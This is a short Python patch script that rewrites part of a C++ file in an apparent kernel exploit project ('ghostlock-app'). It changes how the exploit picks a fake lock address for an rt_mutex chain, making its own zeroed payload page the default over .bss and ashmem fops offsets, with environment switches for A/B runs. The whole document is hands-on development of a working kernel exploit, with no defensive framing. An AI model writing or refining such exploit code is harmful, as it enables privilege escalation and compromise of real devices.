p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

start = s.find("            const uint64_t clean_lock =")
assert start > 0
end = s.find("- 8ULL);", start)
assert end > start
end += len("- 8ULL);")
old = s[start:end]

new = nl.join([
    "            /* The lock window has to be runtime-zero or the chain spins in",
    "             * raw_spin_trylock() and never reaches rt_mutex_dequeue().  The",
    "             * .bss window used earlier is not zero (pstore's register dump",
    "             * shows wait_lock left at 1 plus .rodata pointers in the",
    "             * neighbouring words), and any miscdevice-derived address has a",
    "             * non-zero name pointer right in front of it.  Our own payload",
    "             * page is zeroed and lives at a known alias, so it is the",
    "             * default.  GLK_LOCK_BSS / GLK_LOCK_ASHMEM keep the old windows",
    "             * available for A/B runs. */",
    "            const uint64_t clean_lock =",
    "                    std::getenv(\"GLK_LOCK_BSS\") != nullptr",
    "                        ? clean_alias(0x03d2e808ULL)",
    "                    : std::getenv(\"GLK_LOCK_ASHMEM\") != nullptr",
    "                        ? clean_alias(static_cast<uint64_t>(",
    "                                              ::ghostlock::kernel::ASHMEM_MISC_FOPS_OFF) - 8ULL)",
    "                        : static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.fake_lock);",
])
s = s[:start] + new + s[end:]

# the sweep and arm paths referenced GLK_LOCK_ZERO; keep them consistent
s = s.replace('std::getenv("GLK_LOCK_ZERO") != nullptr', 'std::getenv("GLK_LOCK_BSS") != nullptr')

open(p, 'w', encoding='utf-8', newline='').write(s)
print("default lock is now the payload page")
